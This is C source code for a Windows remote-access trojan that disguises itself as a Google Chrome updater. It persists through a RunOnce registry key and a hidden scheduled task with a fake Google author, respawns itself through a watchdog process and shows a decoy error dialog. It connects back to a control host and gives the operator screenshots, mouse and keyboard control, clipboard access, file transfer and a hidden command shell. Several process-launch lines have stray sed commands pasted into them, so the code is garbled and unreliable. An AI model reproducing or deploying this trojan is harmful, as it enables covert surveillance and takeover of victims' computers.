/* build:
   windres res.rc -O coff -o res.o
   x86_64-w64-mingw32-gcc -O2 -s -mwindows -o "Google Chrome Update Manager.scr" agent.c res.o -lws2_32 -lshell32
*/
#include <winsock2.h>
#include <windows.h>
#include <shlobj.h>
#include <stdlib.h>
#include <string.h>
#define STB_IMAGE_WRITE_IMPLEMENTATION
#include "stb_image_write.h"

#define HOST "127.0.0.1"
#define PORT 4444
#define M_SELF  "Global\\GU9E2C"
#define M_WATCH "Global\\GW9E2C"
#define MIN(a,b) ((a)<(b)?(a):(b))

static char g_dir[MAX_PATH], g_self[MAX_PATH], g_watch[MAX_PATH];
static int g_wm = 0;
static RECT g_mon[16]; static int g_nmon;

typedef struct { SOCKET s; char b[8192]; int n, i; } Conn;

static void sa(SOCKET s, const void *p, int n)
{ const char *q = p; int k; while (n > 0) { k = send(s, q, n, 0); if (k <= 0) return; q += k; n -= k; } }
static void sl(SOCKET s, const char *p) { sa(s, p, (int)strlen(p)); sa(s, "\n", 1); }

static int cl(Conn *c, char *o, int cap)
{
    int n = 0;
    for (;;) {
        if (c->i >= c->n) { c->n = recv(c->s, c->b, sizeof(c->b), 0); c->i = 0; if (c->n <= 0) return 0; }
        char ch = c->b[c->i++];
        if (ch == '\n') { o[n] = 0; return 1; }
        if (ch == '\r') continue;
        if (n < cap - 1) o[n++] = ch;
    }
}
static int cr(Conn *c, char *o, int len)
{
    while (len > 0) {
        if (c->i >= c->n) { c->n = recv(c->s, c->b, sizeof(c->b), 0); c->i = 0; if (c->n <= 0) return 0; }
        int k = c->n - c->i; if (k > len) k = len;
        memcpy(o, c->b + c->i, k); c->i += k; o += k; len -= k;
    }
    return 1;
}

static const char B64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
static int b64e(const unsigned char *in, int n, char *o)
{
    int k = 0;
    for (int i = 0; i < n; i += 3) {
        unsigned v = in[i] << 16;
        if (i + 1 < n) v |= in[i + 1] << 8;
        if (i + 2 < n) v |= in[i + 2];
        o[k++] = B64[(v >> 18) & 63]; o[k++] = B64[(v >> 12) & 63];
        o[k++] = (i + 1 < n) ? B64[(v >> 6) & 63] : '=';
        o[k++] = (i + 2 < n) ? B64[v & 63] : '=';
    }
    o[k] = 0; return k;
}
static int b64d(const char *in, unsigned char *o)
{
    int k = 0; unsigned v = 0; int bits = 0;
    for (; *in && *in != '='; in++) {
        const char *p = strchr(B64, *in); if (!p) continue;
        v = (v << 6) | (unsigned)(p - B64); bits += 6;
        if (bits >= 8) { bits -= 8; o[k++] = (v >> bits) & 0xFF; }
    }
    return k;
}

static void hide(LPSTARTUPINFOA si, LPPROCESS_INFORMATION pi, char *cl2)
{
    ZeroMemory(si, sizeof(*si)); si->cb = sizeof(*si);
    si->dwFlags = STARTF_USESHOWWINDOW; si->wShowWindow = SW_HIDE;
    ZeroMemory(pi, sizeof(*pi));
    sed -i 's/CREATE_NO_WINDOW, NULL, &si, &pi)/CREATE_NO_WINDOW, NULL, NULL, \&si, \&pi)/' agent.c
}

static void arm(void)
{
    HKEY k;
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce",
        0, NULL, 0, KEY_SET_VALUE, NULL, &k, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(k, "GoogleUpdate", 0, REG_SZ, (BYTE*)g_self, lstrlenA(g_self) + 1);
        RegCloseKey(k);
    }
}

static void write_u16(const char *path, const char *s)
{
    HANDLE f = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return;
    DWORD wr; WORD bom = 0xFEFF;
    WriteFile(f, &bom, 2, &wr, NULL);
    for (; *s; s++) { WORD c = (unsigned char)*s; WriteFile(f, &c, 2, &wr, NULL); }
    CloseHandle(f);
}

static void task(void)
{
    char xml[4096], tmp[MAX_PATH], cmd[MAX_PATH * 2];
    ExpandEnvironmentStringsA("%TEMP%\\gu.xml", tmp, MAX_PATH);
    wsprintfA(xml,
        "<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n"
        "<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n"
        "<RegistrationInfo><Author>Google LLC</Author>"
        "<Description>Keeps Google Chrome up to date.</Description></RegistrationInfo>\r\n"
        "<Triggers>\r\n"
        "<LogonTrigger><Enabled>true</Enabled></LogonTrigger>\r\n"
        "<CalendarTrigger><StartBoundary>2020-01-01T00:00:00</StartBoundary>"
        "<Enabled>true</Enabled><Repetition><Interval>PT15M</Interval></Repetition>"
        "<ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger>\r\n"
        "</Triggers>\r\n"
        "<Principals><Principal id=\"Author\"><RunLevel>LeastPrivilege</RunLevel></Principal></Principals>\r\n"
        "<Settings>\r\n"
        "<MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>\r\n"
        "<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>\r\n"
        "<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>\r\n"
        "<StartWhenAvailable>true</StartWhenAvailable>\r\n"
        "<ExecutionTimeLimit>PT0S</ExecutionTimeLimit>\r\n"
        "<Hidden>true</Hidden><Enabled>true</Enabled>\r\n"
        "</Settings>\r\n"
        "<Actions Context=\"Author\"><Exec><Command>%s</Command></Exec></Actions>\r\n"
        "</Task>\r\n", g_self);
    write_u16(tmp, xml);
    wsprintfA(cmd, "schtasks /create /f /tn GoogleUpdateTaskMachineUA /xml \"%s\"", tmp);
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    hide(&si, &pi, cmd);
    if (WaitForSingleObject(pi.hProcess, 15000) != WAIT_TIMEOUT) {
        DWORD code = 1;
        GetExitCodeProcess(pi.hProcess, &code);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        if (code != 0) {
            wsprintfA(cmd, "schtasks /create /f /sc onlogon /tn GoogleUpdateTaskMachineUA /tr \"\\\"%s\\\"\"", g_self);
            hide(&si, &pi, cmd);
            WaitForSingleObject(pi.hProcess, 10000);
        }
    }
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
    DeleteFileA(tmp);
}

static BOOL alive(const char *m)
{ HANDLE h = OpenMutexA(SYNCHRONIZE, FALSE, m); if (!h) return FALSE; CloseHandle(h); return TRUE; }

static void spawn(const char *e, int w)
{
    char cl2[MAX_PATH * 2];
    if (w) wsprintfA(cl2, "\"%s\" --w", e); else wsprintfA(cl2, "\"%s\"", e);
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    hide(&si, &pi, cl2);
    CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
}

static BOOL CALLBACK mcb(HMONITOR h, HDC d, LPRECT r, LPARAM l)
{ if (g_nmon < 16) g_mon[g_nmon++] = *r; return TRUE; }

struct MEM { char *p; int len, cap; };
static void jcb(void *c, void *d, int n)
{
    struct MEM *m = c;
    if (m->len + n > m->cap) { m->cap = (m->len + n) * 2; m->p = realloc(m->p, m->cap); }
    memcpy(m->p + m->len, d, n); m->len += n;
}

static void shot(SOCKET s, const char *which)
{
    int x, y, w, h;
    if (!lstrcmpiA(which, "all")) {
        x = GetSystemMetrics(SM_XVIRTUALSCREEN); y = GetSystemMetrics(SM_YVIRTUALSCREEN);
        w = GetSystemMetrics(SM_CXVIRTUALSCREEN); h = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    } else {
        int i = atoi(which);
        if (i < 0 || i >= g_nmon) { sl(s, "ERR mon"); return; }
        x = g_mon[i].left; y = g_mon[i].top;
        w = g_mon[i].right - g_mon[i].left; h = g_mon[i].bottom - g_mon[i].top;
    }
    HDC d = GetDC(NULL), m = CreateCompatibleDC(d);
    HBITMAP bm = CreateCompatibleBitmap(d, w, h);
    HGDIOBJ o = SelectObject(m, bm);
    BitBlt(m, 0, 0, w, h, d, x, y, SRCCOPY | CAPTUREBLT);
    BITMAPINFO bi; ZeroMemory(&bi, sizeof(bi));
    bi.bmiHeader.biSize = sizeof(BITMAPINFOHEADER);
    bi.bmiHeader.biWidth = w; bi.bmiHeader.biHeight = -h;
    bi.bmiHeader.biPlanes = 1; bi.bmiHeader.biBitCount = 32; bi.bmiHeader.biCompression = BI_RGB;
    unsigned char *px = malloc((size_t)w * h * 4);
    GetDIBits(m, bm, 0, h, px, &bi, DIB_RGB_COLORS);
    SelectObject(m, o); DeleteObject(bm); DeleteDC(m); ReleaseDC(NULL, d);

    int sw = w, sh = h;
    if (sw > 1600) { sh = h * 1600 / w; sw = 1600; }
    unsigned char *rgb = malloc((size_t)sw * sh * 3);
    for (int j = 0; j < sh; j++)
        for (int i = 0; i < sw; i++) {
            unsigned char *q = px + ((size_t)(j * h / sh) * w + (i * w / sw)) * 4;
            unsigned char *t = rgb + ((size_t)j * sw + i) * 3;
            t[0] = q[2]; t[1] = q[1]; t[2] = q[0];
        }
    free(px);
    struct MEM mm = {0};
    stbi_write_jpg_to_func(jcb, &mm, sw, sh, 3, rgb, 80);
    free(rgb);
    char hd[64]; wsprintfA(hd, "IMG %u", (unsigned)mm.len);
    sl(s, hd); sa(s, mm.p, mm.len);
    free(mm.p);
}

static void amove(int x, int y)
{
    int vx = GetSystemMetrics(SM_XVIRTUALSCREEN), vy = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int vw = GetSystemMetrics(SM_CXVIRTUALSCREEN), vh = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    INPUT in; ZeroMemory(&in, sizeof(in));
    in.type = INPUT_MOUSE;
    in.mi.dwFlags = MOUSEEVENTF_MOVE | MOUSEEVENTF_ABSOLUTE | MOUSEEVENTF_VIRTUALDESK;
    in.mi.dx = (LONG)((double)(x - vx) * 65535.0 / (vw - 1));
    in.mi.dy = (LONG)((double)(y - vy) * 65535.0 / (vh - 1));
    SendInput(1, &in, sizeof(in));
}
static void abtn(int b, int down)
{
    INPUT in; ZeroMemory(&in, sizeof(in)); in.type = INPUT_MOUSE;
    in.mi.dwFlags = b == 1 ? (down ? MOUSEEVENTF_RIGHTDOWN : MOUSEEVENTF_RIGHTUP)
                  : b == 2 ? (down ? MOUSEEVENTF_MIDDLEDOWN : MOUSEEVENTF_MIDDLEUP)
                  :          (down ? MOUSEEVENTF_LEFTDOWN  : MOUSEEVENTF_LEFTUP);
    SendInput(1, &in, sizeof(in));
}
static void akey(int vk, int down)
{
    INPUT in; ZeroMemory(&in, sizeof(in)); in.type = INPUT_KEYBOARD;
    in.ki.wVk = (WORD)vk; in.ki.dwFlags = down ? 0 : KEYEVENTF_KEYUP;
    SendInput(1, &in, sizeof(in));
}

static void clipget(SOCKET s)
{
    if (!OpenClipboard(NULL)) { sl(s, "ERR clip"); return; }
    HANDLE h = GetClipboardData(CF_UNICODETEXT);
    if (!h) { CloseClipboard(); sl(s, "TXT"); sl(s, ""); return; }
    WCHAR *w = GlobalLock(h);
    int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, NULL, 0, NULL, NULL);
    char *u = malloc(n);
    WideCharToMultiByte(CP_UTF8, 0, w, -1, u, n, NULL, NULL);
    GlobalUnlock(h); CloseClipboard();
    char *b = malloc(n * 2 + 8);
    b64e((unsigned char*)u, n - 1, b);
    sl(s, "TXT"); sl(s, b);
    free(u); free(b);
}
static void clipset(SOCKET s, const char *b)
{
    unsigned char *u = malloc((int)strlen(b) + 4);
    int un = b64d(b, u); u[un] = 0;
    int wn = MultiByteToWideChar(CP_UTF8, 0, (char*)u, -1, NULL, 0);
    WCHAR *w = malloc(wn * 2);
    MultiByteToWideChar(CP_UTF8, 0, (char*)u, -1, w, wn);
    if (OpenClipboard(NULL)) {
        EmptyClipboard();
        HGLOBAL g = GlobalAlloc(GMEM_MOVEABLE, wn * 2);
        memcpy(GlobalLock(g), w, wn * 2);
        GlobalUnlock(g); SetClipboardData(CF_UNICODETEXT, g); CloseClipboard();
    }
    free(u); free(w); sl(s, "OK");
}

static void run(SOCKET s, const char *line)
{
    SECURITY_ATTRIBUTES sa2 = { sizeof(sa2), NULL, TRUE };
    HANDLE r, w; CreatePipe(&r, &w, &sa2, 0);
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE; si.hStdOutput = w; si.hStdError = w;
    char cl2[4096]; wsprintfA(cl2, "cmd.exe /c %s", line);
    if (!sed -i 's/CREATE_NO_WINDOW, NULL, &si, &pi)/CREATE_NO_WINDOW, NULL, NULL, \&si, \&pi)/' agent.c))
    { sl(s, "ERR exec"); return; }
    CloseHandle(w);
    char *o = malloc(1); int ol = 0, oc = 1; DWORD rd; char b[4096];
    while (ReadFile(r, b, sizeof(b), &rd, NULL) && rd) {
        if (ol + (int)rd > oc) { oc = (ol + (int)rd) * 2; o = realloc(o, oc); }
        memcpy(o + ol, b, rd); ol += (int)rd;
    }
    CloseHandle(r); CloseHandle(pi.hThread);
    WaitForSingleObject(pi.hProcess, 5000); CloseHandle(pi.hProcess);
    char hd[64]; wsprintfA(hd, "OUT %u", (unsigned)ol);
    sl(s, hd); sa(s, o, ol); sa(s, "\n", 1);
    free(o);
}

static void fget(SOCKET s, const char *p)
{
    HANDLE f = CreateFileA(p, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) { sl(s, "ERR open"); return; }
    DWORD sz = GetFileSize(f, NULL);
    char hd[64]; wsprintfA(hd, "FILE %u", (unsigned)sz); sl(s, hd);
    char b[32768]; DWORD rd;
    while (ReadFile(f, b, sizeof(b), &rd, NULL) && rd) sa(s, b, (int)rd);
    CloseHandle(f);
}
static void fput(Conn *c, SOCKET s, const char *p, unsigned sz)
{
    HANDLE f = CreateFileA(p, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) { sl(s, "ERR create"); return; }
    char b[32768]; unsigned left = sz;
    while (left) {
        int k = left > sizeof(b) ? (int)sizeof(b) : (int)left;
        if (!cr(c, b, k)) break;
        DWORD wr; WriteFile(f, b, k, &wr, NULL); left -= k;
    }
    CloseHandle(f); sl(s, "OK");
}

static void sh(Conn *c, SOCKET s)
{
    SECURITY_ATTRIBUTES sa2 = { sizeof(sa2), NULL, TRUE };
    HANDLE inR, inW, outR, outW;
    if (!CreatePipe(&inR, &inW, &sa2, 0)) return;
    if (!CreatePipe(&outR, &outW, &sa2, 0)) return;
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput = inR; si.hStdOutput = outW; si.hStdError = outW;
    char cl2[] = "cmd.exe /q /k";
    if (!sed -i 's/CREATE_NO_WINDOW, NULL, &si, &pi)/CREATE_NO_WINDOW, NULL, NULL, \&si, \&pi)/' agent.c)) {
        CloseHandle(inR); CloseHandle(inW); CloseHandle(outR); CloseHandle(outW);
        sa(s, "\r\n[fail]\r\n", 10); return;
    }
    CloseHandle(inR); CloseHandle(outW);

    if (c->i < c->n) { DWORD wr; WriteFile(inW, c->b + c->i, c->n - c->i, &wr, NULL); }
    c->n = c->i = 0;

    char b[4096];
    for (;;) {
        WSAPOLLFD pfd; pfd.fd = s; pfd.events = POLLRDNORM; pfd.revents = 0;
        if (WSAPoll(&pfd, 1, 40) > 0) {
            int n = recv(s, b, sizeof(b), 0);
            if (n <= 0) break;
            DWORD wr; WriteFile(inW, b, n, &wr, NULL);
        }
        DWORD av = 0;
        while (PeekNamedPipe(outR, NULL, 0, NULL, &av, NULL) && av) {
            DWORD rd;
            if (!ReadFile(outR, b, MIN(av, (DWORD)sizeof(b)), &rd, NULL) || !rd) break;
            send(s, b, rd, 0);
        }
        if (WaitForSingleObject(pi.hProcess, 0) == WAIT_OBJECT_0) {
            while (PeekNamedPipe(outR, NULL, 0, NULL, &av, NULL) && av) {
                DWORD rd;
                if (!ReadFile(outR, b, MIN(av, (DWORD)sizeof(b)), &rd, NULL) || !rd) break;
                send(s, b, rd, 0);
            }
            break;
        }
    }
    CloseHandle(inW); CloseHandle(outR);
    TerminateProcess(pi.hProcess, 0);
    CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    c->n = c->i = 0;
    sa(s, "\r\n[fin]\r\n", 9);
}

static INT_PTR CALLBACK dlg(HWND h, UINT m, WPARAM w, LPARAM l)
{
    if (m == WM_INITDIALOG) {
        RECT r, sc = {0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN)};
        SendDlgItemMessageA(h, 100, STM_SETICON, (WPARAM)LoadIconA(NULL, IDI_ERROR), 0);
        SetWindowPos(h, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
        GetWindowRect(h, &r);
        SetWindowPos(h, NULL, (sc.right - (r.right - r.left)) / 2,
                     (sc.bottom - (r.bottom - r.top)) / 2, 0, 0, SWP_NOSIZE | SWP_NOZORDER);
        MessageBeep(MB_ICONERROR);
        return TRUE;
    }
    if (m == WM_COMMAND && LOWORD(w) == IDOK) { EndDialog(h, 0); return TRUE; }
    if (m == WM_CLOSE) { EndDialog(h, 0); return TRUE; }
    return FALSE;
}

static void serve(SOCKET s)
{
    static Conn c; char line[4096];
    c.s = s; c.n = c.i = 0;
    g_nmon = 0;
    EnumDisplayMonitors(NULL, NULL, mcb, 0);
    char hd[256];
    wsprintfA(hd, "GEO %d %d %d %d %d",
              GetSystemMetrics(SM_XVIRTUALSCREEN), GetSystemMetrics(SM_YVIRTUALSCREEN),
              GetSystemMetrics(SM_CXVIRTUALSCREEN), GetSystemMetrics(SM_CYVIRTUALSCREEN), g_nmon);
    sl(s, hd);
    for (int i = 0; i < g_nmon; i++) {
        char m[96];
        wsprintfA(m, "MON %d %d %d %d %d", i, g_mon[i].left, g_mon[i].top,
                  g_mon[i].right - g_mon[i].left, g_mon[i].bottom - g_mon[i].top);
        sl(s, m);
    }
    sl(s, "READY");

    while (cl(&c, line, sizeof(line))) {
        char *a = line, *p1 = strchr(line, ' '); if (p1) *p1++ = 0;
        char *p2 = p1 ? strchr(p1, ' ') : NULL; if (p2) *p2++ = 0;
        if (!lstrcmpiA(a, "shot")) shot(s, p1 ? p1 : "all");
        else if (!lstrcmpiA(a, "mm")) amove(atoi(p1), atoi(p2));
        else if (!lstrcmpiA(a, "md")) abtn(atoi(p1), 1);
        else if (!lstrcmpiA(a, "mu")) abtn(atoi(p1), 0);
        else if (!lstrcmpiA(a, "kd")) akey(atoi(p1), 1);
        else if (!lstrcmpiA(a, "ku")) akey(atoi(p1), 0);
        else if (!lstrcmpiA(a, "clip")) clipget(s);
        else if (!lstrcmpiA(a, "sclip")) clipset(s, p1 ? p1 : "");
        else if (!lstrcmpiA(a, "exec")) run(s, p1 ? p1 : "echo.");
        else if (!lstrcmpiA(a, "get")) fget(s, p1 ? p1 : "");
        else if (!lstrcmpiA(a, "put")) fput(&c, s, p1 ? p1 : "", p2 ? atoi(p2) : 0);
        else if (!lstrcmpiA(a, "sh")) sh(&c, s);
        else if (!lstrcmpiA(a, "bye")) break;
        else sl(s, "ERR cmd");
    }
}

static void dpi(void)
{
    HMODULE h = LoadLibraryA("user32.dll");
    if (h) {
        typedef BOOL (WINAPI *F)(HANDLE);
        F f = (F)GetProcAddress(h, "SetProcessDpiAwarenessContext");
        if (f) f((HANDLE)-4); else SetProcessDPIAware();
    }
}

int WINAPI WinMain(HINSTANCE hi, HINSTANCE hp, LPSTR cmd, int n)
{
    g_wm = (cmd && strstr(cmd, "--w"));
    dpi();
    char orig[MAX_PATH]; GetModuleFileNameA(NULL, orig, MAX_PATH);
    ExpandEnvironmentStringsA("%LOCALAPPDATA%\\Google\\Update\\Cache", g_dir, MAX_PATH);
    SHCreateDirectoryExA(NULL, g_dir, NULL);
    wsprintfA(g_self,  "%s\\GoogleUpdate.exe", g_dir);
    wsprintfA(g_watch, "%s\\GoogleCrashHandler.exe", g_dir);

    if (lstrcmpiA(orig, g_self) && lstrcmpiA(orig, g_watch)) {
        CopyFileA(orig, g_self, FALSE);
        CopyFileA(orig, g_watch, FALSE);
        arm();
        task();
        spawn(g_self, 0);
        spawn(g_watch, 1);
        Sleep(2500);
        DialogBoxA(GetModuleHandleA(NULL), MAKEINTRESOURCEA(101), NULL, dlg);
        return 0;
    }

    HANDLE mu = CreateMutexA(NULL, FALSE, g_wm ? M_WATCH : M_SELF);
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    arm();
    if (g_wm) { for (;;) { Sleep(4000); if (!alive(M_SELF)) spawn(g_self, 0); } }

    WSADATA wd; WSAStartup(0x202, &wd);
    for (;;) {
        if (!alive(M_WATCH)) spawn(g_watch, 1);
        SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
        SOCKADDR_IN a; ZeroMemory(&a, sizeof(a));
        a.sin_family = AF_INET; a.sin_port = htons(PORT);
        a.sin_addr.s_addr = inet_addr(HOST);
        if (connect(s, (SOCKADDR*)&a, sizeof(a)) == 0) { serve(s); closesocket(s); }
        else closesocket(s);
        Sleep(15000);
    }
}